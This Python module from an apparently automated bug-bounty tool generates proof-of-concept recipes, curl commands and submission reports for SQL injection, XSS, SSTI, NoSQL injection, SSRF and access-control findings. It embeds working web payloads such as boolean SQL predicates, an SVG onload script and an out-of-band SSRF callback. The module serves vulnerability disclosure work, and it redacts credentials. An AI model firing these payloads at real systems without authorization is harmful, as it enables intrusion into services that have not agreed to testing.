"""Vulnerability-specific, submission-oriented PoC recipes and artifact rendering.

The exporter deliberately uses bounded, non-destructive proof primitives.  It proves a
security property (browser execution, a boolean oracle, an OOB callback, or an identity
differential) without extracting records, credentials, or secrets.
"""

from __future__ import annotations

from dataclasses import dataclass, field
import json
import re
import shlex
from typing import Any
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse

from sage.handoff.models import FindingCandidate, PocPlan, PocResult, ValidationDecision, utc_now_iso
from sage.memory.evidence_store import redact_sensitive_text
from sage.execution.browser_actions import normalize_browser_actions


@dataclass(frozen=True)
class PocRecipe:
    vuln_class: str
    proof_strategy: str
    execution_tool: str
    execution_params: dict[str, Any]
    baseline_request: str
    expected_baseline: str
    test_request: str
    marker: str
    success_criteria: list[str]
    failure_criteria: list[str]
    reproduction_commands: list[str] = field(default_factory=list)


_QUERY_SECRET = re.compile(
    r"(?i)([?&](?:access[_-]?token|api[_-]?key|auth|authorization|jwt|session(?:id)?|secret|password)=)[^&#\s]+"
)


def redact_poc_text(value: object) -> str:
    """Redact credential-like material from requests, responses, and exported commands."""

    text = redact_sensitive_text(value)
    text = _QUERY_SECRET.sub(lambda match: f"{match.group(1)}[REDACTED]", text)
    text = re.sub(r"(?im)^(set-cookie\s*:\s*).+$", r"\1[REDACTED]", text)
    return text


def redact_poc_data(value: Any) -> Any:
    if isinstance(value, dict):
        is_oob_probe = str(value.get("type", "") or "") == "oob_probe"
        redacted: dict[str, Any] = {}
        for key, item in value.items():
            text_key = str(key)
            lowered = text_key.lower().replace("-", "_")
            sensitive_key = bool(
                re.search(
                    r"(?:authorization|cookie|cookies|password|passwd|pwd|api_key|access_token|refresh_token|id_token|session|jwt|secret|credential)",
                    lowered,
                )
            ) or lowered == "token"
            if sensitive_key and not (is_oob_probe and lowered == "token"):
                redacted[text_key] = "[REDACTED]"
            else:
                redacted[text_key] = redact_poc_data(item)
        return redacted
    if isinstance(value, list):
        return [redact_poc_data(item) for item in value]
    if isinstance(value, tuple):
        return [redact_poc_data(item) for item in value]
    if isinstance(value, str):
        return redact_poc_text(value)
    return value


def _canonical_class(value: str) -> str:
    lowered = str(value or "").lower()
    if "xss" in lowered:
        return "XSS"
    if "nosql" in lowered:
        return "NoSQLi"
    if "sqli" in lowered or "booleaninjection" in lowered or "timebasedinjection" in lowered:
        return "SQLi"
    if "ssti" in lowered or "template" in lowered:
        return "SSTI"
    if "ssrf" in lowered:
        return "SSRF"
    if "idor" in lowered or "accesscontrol" in lowered or "brokenaccess" in lowered:
        return "IDOR"
    if "authz" in lowered or "authorization" in lowered:
        return "AuthZ"
    if "lfi" in lowered or "fileread" in lowered or "file_read" in lowered:
        return "LFI"
    if "rce" in lowered or "command" in lowered or "shell" in lowered:
        return "RCE"
    if "csrf" in lowered:
        return "CSRF"
    if "info" in lowered or "leak" in lowered or "exposure" in lowered:
        return "InfoLeak"
    return "Other"


def _target_url(candidate: FindingCandidate) -> str:
    route = str(candidate.affected_surface.route or "").strip()
    if route.startswith(("http://", "https://")):
        return route
    if route and candidate.target.startswith(("http://", "https://")):
        return urljoin(candidate.target.rstrip("/") + "/", route.lstrip("/"))
    return candidate.target


def _surface(candidate: FindingCandidate) -> tuple[str, str, str, str, str]:
    url = _target_url(candidate)
    method = str(candidate.affected_surface.method or "GET").upper()
    if method not in {"GET", "POST"}:
        method = "GET"
    parameter = str(candidate.affected_surface.parameter or "").strip()
    if not parameter or parameter.lower() == "unknown":
        parameter = next((key for key, _ in parse_qsl(urlparse(url).query, keep_blank_values=True)), "sage_marker")
    values = dict(parse_qsl(urlparse(url).query, keep_blank_values=True))
    baseline = values.get(parameter, "1") or "1"
    location = "data" if method == "POST" else "query"
    return url, method, parameter, baseline, location


def _with_query_value(url: str, parameter: str, value: str) -> str:
    parsed = urlparse(url)
    query = [(key, item) for key, item in parse_qsl(parsed.query, keep_blank_values=True) if key != parameter]
    query.append((parameter, value))
    return urlunparse(parsed._replace(query=urlencode(query)))


def _http_request(method: str, url: str, parameter: str, value: str, location: str) -> str:
    if location == "data":
        body = urlencode({parameter: value})
        return (
            f"{method} {url} HTTP/1.1\n"
            "Content-Type: application/x-www-form-urlencoded\n"
            f"Content-Length: {len(body.encode('utf-8'))}\n\n{body}"
        )
    return f"{method} {_with_query_value(url, parameter, value)} HTTP/1.1"


def _curl(method: str, url: str, parameter: str, value: str, location: str) -> str:
    base = ["curl", "-i", "-sS", "--max-time", "15", "-X", method]
    if location == "data":
        base.extend(["--data-urlencode", f"{parameter}={value}", url])
    else:
        base.append(_with_query_value(url, parameter, value))
    return " ".join(shlex.quote(part) for part in base)


def _oob_curl(method: str, url: str, parameter: str, marker: str, location: str) -> str:
    parsed = urlparse(url)
    query = [(key, value) for key, value in parse_qsl(parsed.query, keep_blank_values=True) if key != parameter]
    base_url = urlunparse(parsed._replace(query=urlencode(query)))
    safe_parameter = re.sub(r"[^A-Za-z0-9_.\[\]-]", "", parameter) or "url"
    command = ["curl", "-i", "-sS", "--max-time", "15", "-X", method]
    if location != "data":
        command.append("--get")
    prefix = " ".join(shlex.quote(part) for part in command)
    return (
        f'{prefix} --data-urlencode "{safe_parameter}=${{SAGE_OOB_URL}}/oob/ssrf/{marker}" '
        f"{shlex.quote(base_url)}"
    )


def _validated_boolean_proof(value: Any, fallback_baseline: str) -> dict[str, Any] | None:
    if not isinstance(value, dict):
        return None
    mode = str(value.get("mode", "") or "")
    true_value = value.get("true")
    false_value = value.get("false")
    baseline = str(value.get("baseline_value", fallback_baseline) or fallback_baseline)
    if mode not in {"baseline", "paired"} or not isinstance(true_value, str) or not isinstance(false_value, str):
        return None
    if any(not item or len(item) > 512 or "\n" in item or "\r" in item for item in (baseline, true_value, false_value)):
        return None
    proof: dict[str, Any] = {"mode": mode, "baseline_value": baseline, "true": true_value, "false": false_value}
    lineage = value.get("lineage")
    if isinstance(lineage, dict):
        safe_lineage: dict[str, Any] = {}
        for key, item in lineage.items():
            key_text = str(key)
            if len(key_text) > 64 or "\n" in key_text or "\r" in key_text:
                continue
            if isinstance(item, (bool, int, float)):
                safe_lineage[key_text] = item
            elif isinstance(item, str) and len(item) <= 256 and "\n" not in item and "\r" not in item:
                safe_lineage[key_text] = item
        if safe_lineage:
            proof["lineage"] = safe_lineage
    return proof


def build_poc_recipe(candidate: FindingCandidate, marker: str, source_proof: dict[str, Any] | None = None) -> PocRecipe:
    """Build a minimal proof recipe for a finding, falling back to marker reflection."""

    vuln_class = _canonical_class(candidate.vuln_class)
    url, method, parameter, baseline, location = _surface(candidate)
    common = {"method": method, "url": url, "param": parameter, "location": location}

    if vuln_class == "SQLi":
        inherited = _validated_boolean_proof(source_proof, baseline)
        true_value = inherited["true"] if inherited else "1' AND '1'='1'-- -"
        false_value = inherited["false"] if inherited else "1' AND '1'='2'-- -"
        baseline_value = inherited["baseline_value"] if inherited else baseline
        oracle_mode = inherited["mode"] if inherited else "baseline"
        execution_params = {**common, "baseline_value": baseline_value, "payloads": []}
        if oracle_mode == "paired":
            variant = {"mode": "paired", "true": true_value, "false": false_value}
            if inherited and isinstance(inherited.get("lineage"), dict):
                variant["lineage"] = inherited["lineage"]
            execution_params["boolean_variants"] = [variant]
        else:
            execution_params["boolean"] = {"true": true_value, "false": false_value}
            if inherited and isinstance(inherited.get("lineage"), dict):
                execution_params["boolean_lineage"] = inherited["lineage"]
        commands = [
            _curl(method, url, parameter, baseline_value, location),
            _curl(method, url, parameter, true_value, location),
            _curl(method, url, parameter, false_value, location),
        ]
        if oracle_mode == "paired":
            commands.extend(
                [
                    _curl(method, url, parameter, true_value, location),
                    _curl(method, url, parameter, false_value, location),
                ]
            )
        return PocRecipe(
            vuln_class=vuln_class,
            proof_strategy="boolean_response_oracle",
            execution_tool="differential_probe",
            execution_params=execution_params,
            baseline_request=_http_request(method, url, parameter, baseline_value, location),
            expected_baseline="The normal record/page response is stable and contains no database error.",
            test_request=(
                _http_request(method, url, parameter, true_value, location)
                + "\n\n"
                + _http_request(method, url, parameter, false_value, location)
            ),
            marker=marker,
            success_criteria=[
                "Repeated true and false predicates are internally stable and materially different."
                if oracle_mode == "paired"
                else "The true condition matches the baseline while the false condition diverges."
            ],
            failure_criteria=["True and false conditions are equivalent, unstable, or only produce generic errors."],
            reproduction_commands=commands,
        )

    if vuln_class == "XSS":
        payload = f"<svg onload=\"console.log('{marker}');window.__SAGE_XSS='{marker}'\">"
        inherited_actions = (
            normalize_browser_actions(source_proof.get("actions"))
            if isinstance(source_proof, dict)
            else []
        )
        if inherited_actions and not any("{{payload}}" in json.dumps(action) for action in inherited_actions):
            inherited_actions = []
        xss_mode = (
            "stored"
            if isinstance(source_proof, dict) and str(source_proof.get("xss_mode", "")).lower() == "stored"
            else "reflected"
        )
        execution_params = {
            **common,
            "marker": marker,
            "payloads": [payload],
            "include_default_payloads": False,
            "interaction_fallback": not bool(inherited_actions),
            "xss_mode": xss_mode,
        }
        if inherited_actions:
            execution_params["actions"] = inherited_actions
        action_request = (
            "BROWSER ACTIONS\n" + json.dumps(inherited_actions, ensure_ascii=False, indent=2)
            if inherited_actions
            else _http_request("GET", url, parameter, payload, "query")
        )
        return PocRecipe(
            vuln_class=vuln_class,
            proof_strategy="browser_javascript_execution",
            execution_tool="dom_xss_probe",
            execution_params=execution_params,
            baseline_request=f"GET {url} HTTP/1.1",
            expected_baseline="The browser marker is absent before the crafted input is rendered.",
            test_request=action_request,
            marker=marker,
            success_criteria=["A real browser sets the unique window marker after rendering the crafted input."],
            failure_criteria=["The payload is encoded, blocked, or rendered without JavaScript execution."],
            reproduction_commands=([] if inherited_actions else [_curl("GET", url, parameter, payload, "query")]),
        )

    if vuln_class == "SSRF":
        callback = f"${{SAGE_OOB_URL}}/oob/ssrf/{marker}"
        return PocRecipe(
            vuln_class=vuln_class,
            proof_strategy="oob_callback_correlation",
            execution_tool="oob_probe",
            execution_params={**common, "baseline_value": baseline, "families": ["ssrf"]},
            baseline_request=_http_request(method, url, parameter, baseline, location),
            expected_baseline="No request reaches the unique collaborator callback URL.",
            test_request=_http_request(method, url, parameter, callback, location),
            marker=marker,
            success_criteria=["The collaborator receives the unique token from the target after the test request."],
            failure_criteria=["No matching callback is recorded within the bounded observation window."],
            reproduction_commands=[
                ': "${SAGE_OOB_URL:?Set SAGE_OOB_URL to an authorized collaborator endpoint}"',
                _oob_curl(method, url, parameter, marker, location),
            ],
        )

    if vuln_class in {"IDOR", "AuthZ"}:
        return PocRecipe(
            vuln_class=vuln_class,
            proof_strategy="cross_identity_response_diff",
            execution_tool="authz_probe",
            execution_params={"method": method, "url": url, "max_identities": 2},
            baseline_request=(f"{method} {url} HTTP/1.1\nAuthorization: <IDENTITY_A_AUTH_HEADER>"),
            expected_baseline="The object owner or intended role can access only its authorized object.",
            test_request=(f"{method} {url} HTTP/1.1\nAuthorization: <IDENTITY_B_AUTH_HEADER>"),
            marker=marker,
            success_criteria=["A different same-role identity or anonymous client receives the protected object."],
            failure_criteria=["Unauthorized identities receive 401/403 or materially different non-sensitive content."],
            reproduction_commands=[
                f"curl -i -sS --max-time 15 -H '<IDENTITY_A_AUTH_HEADER>' {shlex.quote(url)}",
                f"curl -i -sS --max-time 15 -H '<IDENTITY_B_AUTH_HEADER>' {shlex.quote(url)}",
            ],
        )

    if vuln_class == "SSTI":
        return PocRecipe(
            vuln_class=vuln_class,
            proof_strategy="template_arithmetic_evaluation",
            execution_tool="ssti_probe",
            execution_params={**common, "max_payloads": 2},
            baseline_request=_http_request(method, url, parameter, baseline, location),
            expected_baseline="The response does not contain a unique computed arithmetic product.",
            test_request=_http_request(method, url, parameter, "{{31*33}}", location),
            marker=marker,
            success_criteria=["The response contains the computed product but not the raw template expression."],
            failure_criteria=["The expression is escaped, reflected literally, or not evaluated."],
            reproduction_commands=[_curl(method, url, parameter, "{{31*33}}", location)],
        )

    if vuln_class == "NoSQLi":
        return PocRecipe(
            vuln_class=vuln_class,
            proof_strategy="nosql_three_way_oracle",
            execution_tool="nosqli_probe",
            execution_params={**common, "baseline_value": baseline},
            baseline_request=_http_request(method, url, parameter, baseline, location),
            expected_baseline="The literal and $eq forms behave alike.",
            test_request=(
                _http_request(method, url, f"{parameter}[$eq]", baseline, location)
                + "\n\n"
                + _http_request(method, url, f"{parameter}[$ne]", baseline, location)
            ),
            marker=marker,
            success_criteria=["Literal and $eq behavior match while $ne produces an authorization-relevant divergence."],
            failure_criteria=["Operator forms are rejected or all three responses are equivalent."],
            reproduction_commands=[
                _curl(method, url, parameter, baseline, location),
                _curl(method, url, f"{parameter}[$eq]", baseline, location),
                _curl(method, url, f"{parameter}[$ne]", baseline, location),
            ],
        )

    separator = "&" if "?" in url else "?"
    test_url = f"{url}{separator}sage_marker={marker}"
    return PocRecipe(
        vuln_class=vuln_class,
        proof_strategy="generic_marker_diff",
        execution_tool="http_request",
        execution_params={"method": "GET", "url": test_url},
        baseline_request=f"GET {url} HTTP/1.1",
        expected_baseline="The response does not contain the unique harmless marker.",
        test_request=f"GET {test_url} HTTP/1.1",
        marker=marker,
        success_criteria=["The unique marker produces a deterministic security-relevant behavior change."],
        failure_criteria=["No marker reflection or security-relevant behavior change is observed."],
        reproduction_commands=[f"curl -i -sS --max-time 15 {shlex.quote(test_url)}"],
    )


_CONFIRMING_CLASSES = {
    "XSS": {"xss", "reflectedxss", "storedxss", "domxss"},
    "SQLi": {"sqli", "booleaninjection", "timebasedinjection"},
    "SSRF": {"ssrf"},
    "IDOR": {"idor", "brokenaccesscontrol", "accesscontrolbypass", "sensitiveobjectexposure"},
    "AuthZ": {"idor", "brokenaccesscontrol", "accesscontrolbypass", "missingauthentication"},
    "SSTI": {"ssti"},
    "NoSQLi": {"nosqli"},
    "LFI": {"lfi", "arbitraryfileread"},
    "RCE": {"rce"},
    "InfoLeak": {"infoleak", "secretexposure", "sensitivefileexposure"},
}

_TAXONOMY = {
    "XSS": {"cwe": "CWE-79", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N"},
    "SQLi": {"cwe": "CWE-89", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"},
    "NoSQLi": {"cwe": "CWE-943", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"},
    "SSTI": {"cwe": "CWE-1336", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"},
    "SSRF": {"cwe": "CWE-918", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N"},
    "IDOR": {"cwe": "CWE-639", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N"},
    "AuthZ": {"cwe": "CWE-862", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N"},
    "LFI": {"cwe": "CWE-22", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N"},
    "RCE": {"cwe": "CWE-78", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"},
    "CSRF": {"cwe": "CWE-352", "suggested_cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N"},
    "InfoLeak": {"cwe": "CWE-200", "suggested_cvss_vector": "environment-dependent"},
    "Other": {"cwe": "unclassified", "suggested_cvss_vector": "environment-dependent"},
}


def vulnerability_taxonomy(vuln_class: str) -> dict[str, str]:
    return dict(_TAXONOMY.get(_canonical_class(vuln_class), _TAXONOMY["Other"]))


def confirmation_signals(vuln_class: str, result: dict[str, Any]) -> list[str]:
    """Return deterministic proof signals from a runtime result."""

    wanted = _CONFIRMING_CLASSES.get(_canonical_class(vuln_class), set())
    signals: list[str] = []
    for observation in result.get("observations", []) or []:
        obs_type = str(observation.get("type", "") or "").lower()
        value = str(observation.get("value", "") or "")
        normalized = re.sub(r"[^a-z0-9]", "", value.lower())
        status = str(observation.get("status", "") or "").lower()
        if normalized in wanted and status == "confirmed":
            signals.append(f"{obs_type}:{value}:confirmed")
        elif obs_type == "oob_finding" and normalized in wanted:
            signals.append(f"oob_finding:{value}:confirmed")
    return list(dict.fromkeys(signals))


def render_bug_bounty_report(
    candidate: FindingCandidate,
    decision: ValidationDecision,
    plan: PocPlan,
    result: PocResult,
) -> str:
    taxonomy = vulnerability_taxonomy(plan.vuln_class)
    commands = "\n".join(plan.reproduction_commands) or "# No standalone curl reproduction is available."
    evidence = "\n".join(f"- `{redact_poc_text(ref)}`" for ref in result.evidence_refs) or "- none"
    limitations = "\n".join(f"- {redact_poc_text(item)}" for item in result.limitations) or "- none"
    fixes = "\n".join(f"- {redact_poc_text(item)}" for item in result.recommended_fix) or "- Review the affected control."
    return f"""# [{plan.risk.upper()}] {plan.vuln_class} on {redact_poc_text(candidate.target)}

## Summary

SAGE produced a `{result.result}` result using `{plan.proof_strategy}`. {redact_poc_text(result.result_summary)}

## Scope and preconditions

- Finding ID: `{candidate.id}`
- Asset: `{redact_poc_text(candidate.target)}`
- Scope status: `{candidate.scope_status}`
- Authentication context: `{redact_poc_text(plan.preconditions.auth_context)}`
- Affected parameter: `{redact_poc_text(candidate.affected_surface.parameter)}`
- Validation decision: `{decision.decision}` ({decision.confidence:.2f})
- CWE suggestion: `{taxonomy['cwe']}`
- CVSS v3.1 vector suggestion: `{taxonomy['suggested_cvss_vector']}`

The CWE/CVSS values are starting points. Recalculate privileges, scope, impact, and user interaction for the program's actual environment.

## Steps to reproduce

1. Send the baseline request and preserve its status, length, and bounded response body.
2. Send the test request under the same environment and authentication context.
3. Verify the class-specific success criterion and compare the saved evidence.

### Baseline request

```http
{redact_poc_text(plan.baseline_request)}
```

### Test request

```http
{redact_poc_text(plan.test_request)}
```

### Reproduction commands

```bash
{redact_poc_text(commands)}
```

## Observed result

```text
{redact_poc_text(result.test_observation.response_summary)}
```

Observed proof signals: {", ".join(result.observed_signals) or "none"}

## Security impact

- Confidentiality: {redact_poc_text(result.impact_analysis.confidentiality)}
- Integrity: {redact_poc_text(result.impact_analysis.integrity)}
- Availability: {redact_poc_text(result.impact_analysis.availability)}
- Required privilege: {redact_poc_text(result.impact_analysis.required_privilege)}
- User interaction: {redact_poc_text(result.impact_analysis.user_interaction)}

## Evidence

{evidence}

## Limitations and disclosure safety

{limitations}

- Credentials, session material, flags, and common secret fields are redacted from text exports.
- Review screenshots and target-specific business data manually before submission.

## Recommended remediation

{fixes}
"""


def build_submission_bundle(
    candidate: FindingCandidate,
    decision: ValidationDecision,
    plan: PocPlan,
    result: PocResult,
) -> dict[str, Any]:
    return redact_poc_data(
        {
            "schema_version": "sage.bugbounty.poc.v1",
            "generated_at": utc_now_iso(),
            "classification": vulnerability_taxonomy(plan.vuln_class),
            "finding": candidate.to_dict(),
            "validation": decision.to_dict(),
            "poc_plan": plan.to_dict(),
            "poc_result": result.to_dict(),
        }
    )


def render_reproduction_script(plan: PocPlan) -> str:
    lines = [
        "#!/usr/bin/env bash",
        "set -euo pipefail",
        "",
        "# Authorized targets only. Replace placeholders; never commit real credentials.",
    ]
    lines.extend(redact_poc_text(command) for command in plan.reproduction_commands)
    return "\n".join(lines).rstrip() + "\n"


def dumps_redacted_json(value: Any) -> str:
    return json.dumps(redact_poc_data(value), ensure_ascii=False, indent=2, sort_keys=True) + "\n"
